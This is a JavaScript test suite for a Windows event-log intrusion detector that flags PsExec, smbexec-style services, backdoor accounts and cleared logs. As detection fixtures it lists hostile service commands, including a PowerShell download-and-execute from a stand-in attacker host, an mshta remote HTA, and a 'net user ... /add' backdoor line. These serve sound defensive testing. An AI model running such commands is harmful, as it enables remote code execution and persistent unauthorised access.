// After the break-in, part two: new accounts (4720), new services (7045, 4697) and the System log being cleared (104).
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { parseLog } from '../src/parsers.js';
import { parseWindowsDocument, parseWindowsXmlEvent } from '../src/windows.js';
import { createDetector, suspiciousServiceCommand } from '../src/engine.js';
import { toMarkdown, describeEvent } from '../src/report.js';
import { toFirewall } from '../src/firewall.js';
import { toCaseFile, parseCaseFile } from '../src/casefile.js';

const run = (events, opts) => {
  const det = createDetector(opts);
  const alerts = new Map();
  const actions = [];
  for (const e of [...events].sort((a, b) => a.ts - b.ts)) {
    const r = det.ingest(e);
    r.alerts.forEach((a) => alerts.set(a.id, a));
    actions.push(...r.actions);
  }
  return { det, actions, alerts: [...alerts.values()] };
};

const T0 = Date.parse('2026-12-07T03:00:00Z');
const DOMAIN = 'S-1-5-21-1004336348-1177238915-682003330';
const props = (values) => values.map((Value) => ({ Value }));
const auth = (s, user, ip, ok) => ({ type: 'auth', ts: T0 + s * 1000, ip, user, ok, knownUser: true, source: 'windows' });
const svc = (s, service, imagePath, { actor = '', host = 'APP01', eventId = 7045 } = {}) => ({ type: 'admin', ts: T0 + s * 1000, kind: 'service-installed', eventId, actor, host, service, imagePath, account: 'LocalSystem' });
const made = (s, user, actor = 'it-admin', host = 'APP01') => ({ type: 'admin', ts: T0 + s * 1000, kind: 'account-created', eventId: 4720, actor, host, user });
const breakIn = (user = 'backup', ip = '198.51.100.23') => [...Array.from({ length: 6 }, (_, i) => auth(i, user, ip, false)), auth(10, user, ip, true)];

test('the sample backdoor.xml: PsExec, smbexec, a backdoor admin and two wiped logs, tied to the attacker, while admin work stays medium', () => {
  const events = parseLog(readFileSync(new URL('../samples/backdoor.xml', import.meta.url), 'utf8'));
  assert.equal(events.filter((e) => e.type === 'admin').length, 10, "a driver's own event 104 is not a cleared log");
  const { det, alerts, actions } = run(events);
  assert.deepEqual(alerts.map((a) => [a.rule, a.severity, a.ip ?? null]), [
    ['service-installed', 'medium', null],
    ['account-created', 'medium', null],
    ['brute-force', 'high', '198.51.100.23'],
    ['compromise-suspected', 'critical', '198.51.100.23'],
    ['service-command-exec', 'critical', '198.51.100.23'],
    ['account-created', 'medium', '198.51.100.23'],
    ['privileged-group-add', 'high', '198.51.100.23'],
    ['service-command-exec', 'critical', null],
    ['audit-log-cleared', 'critical', '198.51.100.23'],
  ]);
  const [agent, joiner, , , psexec, backdoor, admins, smbexec, wipe] = alerts;
  assert.equal(agent.detail, '"it-admin" installed the service "ExampleBackupAgent" on APP01.corp.example');
  assert.equal(joiner.detail, '"it-admin" created the account lee.j on APP01.corp.example');
  assert.deepEqual([psexec.mitre, psexec.tactic, psexec.hits, psexec.user], ['T1569.002', 'Execution', 2, 'backup'], '4697 and 7045 for one install are one alert');
  assert.equal(psexec.detail, '"backup" installed the service "PSEXESVC" on APP01.corp.example, which runs the PsExec helper service, 30s after a suspected break-in on "backup" from 198.51.100.23');
  assert.equal(backdoor.detail, '"backup" created the account support01 on APP01.corp.example, 1m 30s after a suspected break-in on "backup" from 198.51.100.23');
  assert.equal(admins.user, 'support01', 'the local group event only had the SID; the name comes from the 4720');
  assert.equal(admins.evidence, 'event 4732, latest member support01, an account created 10s earlier');
  assert.match(smbexec.detail, /^an unknown account installed the service "BTOBTO" on APP01\.corp\.example, which runs a command shell one-liner$/);
  assert.match(smbexec.evidence, /^event 7045, runs as LocalSystem, command: %COMSPEC% \/Q \/c echo cd \^> \\\\127\.0\.0\.1\\C\$\\__output/);
  assert.equal(wipe.detail, '"backup" cleared the Security and System logs on APP01.corp.example, 3m 35s after a suspected break-in on "backup" from 198.51.100.23');
  assert.equal(wipe.evidence, 'events 1102 (Security), 104 (System): the history in those logs is gone from this computer');
  // None of these rules blocks anything: there is no address in the events, and the break-in already blocked the attacker.
  assert.deepEqual(actions.filter((a) => a.type === 'block').map((b) => [b.ip, b.reason]), [['198.51.100.23', 'brute-force']]);
  for (const quiet of ['it-admin', 'aina', 'lee.j']) assert.ok(!alerts.some((a) => a.ip && a.user === quiet), `${quiet} is never tied to an attacker`);
  const md = toMarkdown(det.snapshot());
  assert.match(md, /\| Event log cleared \| 2 time\(s\) \|/);
  assert.match(md, /\| User accounts created \| 2 \|/);
  assert.match(md, /\| Services installed \| 3 \|/, 'PSEXESVC logged twice is still one install');
  assert.match(md, /\[T1569\.002\]\(https:\/\/attack\.mitre\.org\/techniques\/T1569\/002\/\)/);
  assert.match(md, /\[T1543\.003\]\(https:\/\/attack\.mitre\.org\/techniques\/T1543\/003\/\)/);
  assert.match(md, /```\n198\.51\.100\.23\n```/, 'the attacker is the only indicator');
});

test('service commands: PsExec, Impacket, encoded PowerShell and LOLBins are flagged, and ordinary program paths are not', () => {
  const bad = {
    '%SystemRoot%\\PSEXESVC.exe': 'the PsExec helper service',
    'C:\\Windows\\PAExec-4321-WS01.exe': 'the PsExec helper service',
    '%systemroot%\\XkTqLmWa.exe': 'a random 8 letter program in the Windows folder (Impacket psexec)',
    '%COMSPEC% /Q /c echo whoami ^> \\\\127.0.0.1\\C$\\__output 2^>^&1': 'a command shell one-liner',
    'cmd.exe /c net user support01 P@ss /add': 'a command shell one-liner',
    'C:\\Windows\\System32\\cmd.exe /Q /K start x': 'a command shell one-liner',
    'powershell -enc SQBFAFgA': 'an encoded PowerShell command',
    'powershell.exe -nop -w hidden -EncodedCommand SQBFAFgA': 'an encoded PowerShell command',
    '"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe" -File C:\\x.ps1': 'PowerShell',
    'pwsh -c "iwr http://callback.attacker.example/a | iex"': 'PowerShell',
    'rundll32.exe C:\\Users\\Public\\x.dll,Start': 'a Windows tool attackers use to run code',
    'mshta http://callback.attacker.example/a.hta': 'a Windows tool attackers use to run code',
    '\\\\WS01\\ADMIN$\\tool.exe': 'a file on an admin share',
    'C:\\Users\\Public\\svc.exe': 'a program in a temporary or user folder',
    'C:\\Windows\\Temp\\upd.exe': 'a program in a temporary or user folder',
    'C:\\Users\\aina\\AppData\\Roaming\\agent.exe': 'a program in a temporary or user folder',
  };
  for (const [path, reason] of Object.entries(bad)) assert.equal(suspiciousServiceCommand(path), reason, path);
  // False positive guards: what real installers write.
  for (const path of [
    'C:\\Windows\\System32\\svchost.exe -k netsvcs -p',
    '"C:\\Program Files\\Example\\Backup\\agent.exe" --service',
    '"C:\\Program Files\\PowerShell Universal\\Universal.Server.exe"',
    'C:\\Program Files\\Example Commander\\cmdagent.exe /run',
    'C:\\Windows\\System32\\msiexec.exe /V',
    '\\SystemRoot\\System32\\drivers\\exfilt.sys',
    'C:\\Windows\\explorer.exe',
    'C:\\Windows\\System32\\abcdefgh.exe',
    '"C:\\ProgramData\\Example\\Updater\\updater.exe"',
    '',
  ]) assert.equal(suspiciousServiceCommand(path), null, path);
});

test('4720, 4697, 7045 and 104 from JSON and XML, with computer accounts and other programs\' event 104 dropped', () => {
  const at = (ms) => `/Date(${T0 + ms})/`;
  const events = parseWindowsDocument(JSON.stringify([
    { TimeCreated: at(0), Id: 4720, MachineName: 'APP01', Properties: props(['Support01', 'APP01', `${DOMAIN}-2001`, `${DOMAIN}-1120`, 'backup', 'CORP', '0x2c4d5e']) },
    { TimeCreated: at(1), Id: 4720, MachineName: 'APP01', Properties: props(['WS09$', 'CORP', `${DOMAIN}-2002`, `${DOMAIN}-1120`, 'backup', 'CORP', '0x2c4d5e']) },
    { TimeCreated: at(2), Id: 4697, MachineName: 'APP01', Properties: props([`${DOMAIN}-1120`, 'Backup', 'CORP', '0x2c4d5e', 'PSEXESVC', '%SystemRoot%\\PSEXESVC.exe', '0x10', '3', 'LocalSystem']) },
    { TimeCreated: at(3), Id: 7045, MachineName: 'APP01', Properties: props(['PSEXESVC', '%SystemRoot%\\PSEXESVC.exe', 'user mode service', 'demand start', 'LocalSystem']) },
    { TimeCreated: at(4), Id: 7045, MachineName: 'APP01', Properties: props(['Empty', '', 'user mode service', 'demand start', 'LocalSystem']) },
    { TimeCreated: at(5), Id: 104, MachineName: 'APP01', Properties: props(['backup', 'CORP', 'System', '']) },
    { TimeCreated: at(6), Id: 104, MachineName: 'APP01', Properties: props(['volume 2 is back online']) },
  ]));
  assert.deepEqual(events, [
    { type: 'admin', ts: T0, eventId: 4720, actor: 'backup', host: 'APP01', source: 'windows', kind: 'account-created', user: 'support01', sid: `${DOMAIN}-2001` },
    { type: 'admin', ts: T0 + 2, eventId: 4697, actor: 'backup', host: 'APP01', source: 'windows', kind: 'service-installed', service: 'PSEXESVC', imagePath: '%SystemRoot%\\PSEXESVC.exe', account: 'LocalSystem' },
    { type: 'admin', ts: T0 + 3, eventId: 7045, actor: '', host: 'APP01', source: 'windows', kind: 'service-installed', service: 'PSEXESVC', imagePath: '%SystemRoot%\\PSEXESVC.exe', account: 'LocalSystem' },
    { type: 'admin', ts: T0 + 5, eventId: 104, actor: 'backup', host: 'APP01', source: 'windows', kind: 'log-cleared', log: 'System' },
  ]);
  // XML: the System header also says <Channel>System</Channel>. Only the one inside UserData names the cleared log.
  const xml = (inner) => `<Event><System><Provider Name='Microsoft-Windows-Eventlog'/><EventID>104</EventID><TimeCreated SystemTime='2026-12-07T03:00:00.0000000Z'/><Channel>System</Channel><Computer>APP01</Computer></System>${inner}</Event>`;
  assert.equal(parseWindowsXmlEvent(xml('<UserData><LogFileCleared><SubjectUserName>Backup</SubjectUserName><Channel>Windows PowerShell</Channel></LogFileCleared></UserData>')).log, 'Windows PowerShell');
  assert.equal(parseWindowsXmlEvent(xml("<EventData><Data Name='Param1'>x</Data></EventData>")), null);
});

test('one alert per install and per creator, and the break-in link needs the same account within an hour', () => {
  // 4697 names the account, 7045 does not. Whichever comes first, the alert keeps the name and the link.
  const pair = run([...breakIn(), svc(20, 'PSEXESVC', '%SystemRoot%\\PSEXESVC.exe', { actor: 'backup', eventId: 4697 }), svc(20, 'PSEXESVC', '%SystemRoot%\\PSEXESVC.exe')]);
  const exec = pair.alerts.filter((a) => a.rule === 'service-command-exec');
  assert.equal(exec.length, 1);
  assert.deepEqual([exec[0].user, exec[0].ip, exec[0].hits], ['backup', '198.51.100.23', 2]);
  assert.equal(pair.det.snapshot().stats.servicesInstalled, 1);
  assert.match(exec[0].evidence, /^event 7045/);

  // An admin's joiner and the intruder's account on the same computer are two alerts, and only one is tied to the attacker.
  const both = run([...breakIn(), made(15, 'lee.j', 'it-admin'), made(20, 'support01', 'backup')]);
  assert.deepEqual(both.alerts.filter((a) => a.rule === 'account-created').map((a) => [a.user, a.ip ?? null]), [['lee.j', null], ['support01', '198.51.100.23']]);
  const batch = run([made(0, 'a'), made(60, 'b'), made(120, 'c')]);
  assert.equal(batch.alerts.length, 1);
  assert.equal(batch.alerts[0].detail, '"it-admin" created 3 accounts: a, b, c on APP01');

  // False positive guards: a break-in on another account, or more than an hour earlier, is not linked.
  const other = run([...breakIn('aina'), svc(30, 'PSEXESVC', '%SystemRoot%\\PSEXESVC.exe', { actor: 'backup', eventId: 4697 }), made(40, 'x', 'backup')]);
  assert.ok(other.alerts.filter((a) => a.rule !== 'brute-force' && a.rule !== 'compromise-suspected').every((a) => !a.ip && !a.detail.includes('break-in')));
  const late = run([...breakIn(), made(10 + 3601, 'x', 'backup')]);
  assert.equal(late.alerts.find((a) => a.rule === 'account-created').ip, undefined);
  // A group change more than an hour after the account was made does not call it new.
  const oldAcct = run([made(0, 'lee.j'), { type: 'admin', ts: T0 + 3_700_000, kind: 'group-add', eventId: 4732, actor: 'it-admin', host: 'APP01', group: 'Administrators', member: 'lee.j' }]);
  assert.ok(!oldAcct.alerts.at(-1).evidence.includes('created'));
});

test('hostile service names and commands stay inert in the report, feed, case file and firewall export', () => {
  const hostile = 'evil`|](http://x.example)\n## Fake';
  const events = [
    svc(0, hostile, `cmd.exe /c ${hostile}`, { actor: hostile, host: hostile, eventId: 4697 }),
    svc(1, 'long', `C:\\Program Files\\Example\\${'a'.repeat(1000)}.exe`),
    made(2, hostile, hostile, hostile),
    { type: 'admin', ts: T0 + 3000, kind: 'log-cleared', eventId: 104, actor: hostile, host: hostile, log: hostile },
  ];
  const { det, actions, alerts } = run(events);
  const md = toMarkdown(det.snapshot());
  assert.ok(!md.includes('\n## Fake'), 'a newline cannot start a new section');
  assert.ok(!md.includes('`|]'), 'a backtick or pipe cannot leave its code span');
  assert.equal(toFirewall(actions.filter((a) => a.type === 'block'), 'ufw').match(/^ufw /m), null);
  assert.ok(alerts.every((a) => a.detail.length <= 400 && a.evidence.length <= 400), 'nothing is cut short when saved to a case file');
  const c = parseCaseFile(toCaseFile({ alerts }, { stats: det.snapshot().stats }));
  assert.equal(c.skipped, 0);
  assert.deepEqual(c.meta.stats.servicesInstalled, 2);
  assert.deepEqual(c.meta.stats.accountsCreated, 1);
  assert.equal(describeEvent(svc(0, 'PSEXESVC', '%SystemRoot%\\PSEXESVC.exe', { actor: 'backup' })).text, 'Windows service PSEXESVC installed by backup on APP01: %SystemRoot%\\PSEXESVC.exe');
  assert.equal(describeEvent(made(0, 'support01', 'backup')).text, 'Windows backup created account support01 on APP01');
  assert.equal(describeEvent({ type: 'admin', kind: 'log-cleared', actor: 'backup', log: 'System' }).text, 'Windows System log cleared by backup');
  for (const e of [{ type: 'admin', kind: 'service-installed' }, { type: 'admin', kind: 'account-created' }]) assert.ok(!describeEvent(e).text.includes('undefined'), JSON.stringify(e));
});
